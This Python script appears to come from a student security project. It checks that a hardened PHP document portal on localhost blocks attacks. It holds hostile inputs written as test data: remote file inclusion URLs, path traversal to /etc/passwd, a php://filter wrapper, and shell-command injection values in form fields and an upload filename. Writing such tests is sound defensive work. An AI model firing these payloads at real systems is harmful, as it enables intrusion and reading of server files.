#!/usr/bin/env python3
"""
Automated Proof-of-Remediation (Stage e) Verification Script
DocLab Utility Portal — Kemjar Final Project (RFI & OS Command Injection)

Verifies against the hardened target (default: http://127.0.0.1:8081):
  1. HTTP security response headers & server fingerprint hardening
  2. Legitimate functionality still works (Dashboard, Doc Viewer allowlist, PDF conversion)
  3. RFI & LFI/Path Traversal attacks are blocked (HTTP 400, no remote/local execution)
  4. OS Command Injection & malicious file upload attempts are blocked (HTTP 400)
"""

import io
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid

BASE_URL = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8081"


def make_minimal_pdf() -> bytes:
    """Build a tiny, valid 1-page PDF document in memory for testing pdftoppm."""
    objects = [
        b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n",
        b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n",
        b"3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 100] /Contents 4 0 R >>\nendobj\n",
        b"4 0 obj\n<< /Length 0 >>\nstream\n\nendstream\nendobj\n",
    ]
    buf = io.BytesIO()
    buf.write(b"%PDF-1.4\n")
    offsets = [0]
    for obj in objects:
        offsets.append(buf.tell())
        buf.write(obj)
    xref_pos = buf.tell()
    buf.write(f"xref\n0 {len(objects) + 1}\n".encode())
    buf.write(b"0000000000 65535 f \n")
    for off in offsets[1:]:
        buf.write(f"{off:010d} 00000 n \n".encode())
    buf.write(
        f"trailer\n<< /Size {len(objects) + 1} /Root 1 0 R >>\nstartxref\n{xref_pos}\n%%EOF\n".encode()
    )
    return buf.getvalue()


def http_get(path: str):
    url = BASE_URL + path
    req = urllib.request.Request(url, method="GET")
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", errors="replace")


def http_post_multipart(path: str, fields: dict, file_field: tuple):
    boundary = "----DocLabProof" + uuid.uuid4().hex
    body = io.BytesIO()
    for name, value in fields.items():
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        body.write(f"{value}\r\n".encode())

    field_name, filename, content_type, data = file_field
    body.write(f"--{boundary}\r\n".encode())
    body.write(
        f'Content-Disposition: form-data; name="{field_name}"; filename="{filename}"\r\n'.encode()
    )
    body.write(f"Content-Type: {content_type}\r\n\r\n".encode())
    body.write(data)
    body.write(b"\r\n")
    body.write(f"--{boundary}--\r\n".encode())

    req = urllib.request.Request(
        BASE_URL + path,
        data=body.getvalue(),
        method="POST",
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", errors="replace")


def run_tests():
    passed = 0
    failed = 0

    def check(name: str, condition: bool, detail: str = ""):
        nonlocal passed, failed
        status = "PASS" if condition else "FAIL"
        if condition:
            passed += 1
        else:
            failed += 1
        print(f"[{status}] {name}" + (f" -> {detail}" if detail else ""))

    print(f"=== Proof-of-Remediation Verification against {BASE_URL} ===\n")

    # 1. Security Headers, Fingerprinting & Static Assets
    code, headers, body = http_get("/index.php")
    hdr_lower = {k.lower(): v for k, v in headers.items()}
    check("Dashboard loads cleanly (Office 2003 XP UI)", code == 200 and "HARDENED BUILD" in body and "DocLab Office 2003" in body, f"HTTP {code}")
    check("X-Powered-By removed (expose_php=Off)", "x-powered-by" not in hdr_lower, str(hdr_lower.get("x-powered-by")))
    check("Server banner minimized (ServerTokens Prod)", hdr_lower.get("server", "") == "Apache", f"Server={hdr_lower.get('server')}")
    check("X-Content-Type-Options: nosniff", hdr_lower.get("x-content-type-options") == "nosniff")
    check("X-Frame-Options: DENY", hdr_lower.get("x-frame-options") == "DENY")
    check("Content-Security-Policy present (strict script-src 'self')", "script-src 'self'" in hdr_lower.get("content-security-policy", ""))

    code, _, js_body = http_get("/dropzone.js")
    check("External dropzone.js loads cleanly under CSP", code == 200 and "addEventListener" in js_body, f"HTTP {code}")

    # 2. Direct access to /pages/ blocked by Apache
    code, _, _ = http_get("/pages/about.php")
    check("Direct access to /pages/about.php denied", code == 403, f"HTTP {code}")

    # 3. Legitimate Doc Viewer allowlist works
    code, _, body = http_get("/viewer.php?page=about")
    check("Doc Viewer normal key (?page=about)", code == 200 and "About DocLab Utility Portal" in body, f"HTTP {code}")

    code, _, body = http_get("/viewer.php?page=status")
    check(
        "Doc Viewer normal key (?page=status) confirms allow_url_include Off & shell/socket disabled",
        code == 200 and "allow_url_include" in body and "Off" in body and "Yes (" in body,
        f"HTTP {code}",
    )

    # 4. RFI & LFI Proof Tests (must all be blocked with HTTP 400)
    rfi_cases = [
        ("RFI remote HTTP URL (rfi-server/demo.txt)", "/viewer.php?page=http://rfi-server:8000/demo.txt"),
        ("LFI path traversal (/etc/passwd)", "/viewer.php?page=../../../../etc/passwd"),
        ("Raw relative path (pages/about.php)", "/viewer.php?page=pages/about.php"),
        ("PHP stream wrapper (php://filter)", "/viewer.php?page=php://filter/convert.base64-encode/resource=index.php"),
    ]
    rfi_markers = (
        "[RFI PROOF OF EXECUTION]",
        "REMOTE FILE INCLUSION SUCCESSFUL",
        "YOU'VE BEEN TROLLED",
        "THE JIGSAW GANG",
        "root:x:0:0",
    )
    for label, path in rfi_cases:
        code, _, body = http_get(path)
        blocked = (
            code == 400
            and all(m not in body for m in rfi_markers)
            and "Request Blocked" in body
        )
        check(f"Blocked: {label}", blocked, f"HTTP {code}")

    # 5. Legitimate PDF conversion still works
    valid_pdf = make_minimal_pdf()
    code, _, body = http_post_multipart(
        "/convert.php",
        {"format": "png", "dpi": "150", "prefix": "page"},
        ("pdf", "sample.pdf", "application/pdf", valid_pdf),
    )
    check("PDF Converter legitimate upload works", code == 200 and "Converted Pages (1)" in body, f"HTTP {code}")

    # 6. Command Injection Proof Tests (must all be blocked with HTTP 400, zero execution)
    cmdi_cases = [
        ("CMDi via prefix (; id; whoami; hostname)", {"format": "png", "dpi": "150", "prefix": "page; id; whoami; hostname"}, "sample.pdf", valid_pdf),
        ("CMDi via prefix ($() substitution)", {"format": "png", "dpi": "150", "prefix": "page$(id)"}, "sample.pdf", valid_pdf),
        ("CMDi via dpi (150; id)", {"format": "png", "dpi": "150; id", "prefix": "page"}, "sample.pdf", valid_pdf),
        ("CMDi via format (png; id)", {"format": "png; id", "dpi": "150", "prefix": "page"}, "sample.pdf", valid_pdf),
        ("Invalid PDF disguised as .pdf (PHP file)", {"format": "png", "dpi": "150", "prefix": "page"}, "shell.pdf", b"<?php echo 'pwn'; ?>"),
    ]
    for label, fields, fname, fbytes in cmdi_cases:
        code, _, body = http_post_multipart(
            "/convert.php",
            fields,
            ("pdf", fname, "application/pdf", fbytes),
        )
        blocked = code == 400 and "uid=" not in body and "www-data" not in body and "Request Blocked" in body
        check(f"Blocked: {label}", blocked, f"HTTP {code}")

    # 7. Command Injection via uploaded filename (server ignores filename -> converts safely without executing id)
    code, _, body = http_post_multipart(
        "/convert.php",
        {"format": "png", "dpi": "150", "prefix": "page"},
        ("pdf", "doc;id;whoami;.pdf", "application/pdf", valid_pdf),
    )
    check(
        "Neutralized: CMDi in uploaded filename (ignored by random jobId)",
        code == 200 and "uid=" not in body and "Converted Pages (1)" in body,
        f"HTTP {code}",
    )

    print(f"\nSummary: {passed} passed, {failed} failed")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.exit(run_tests())
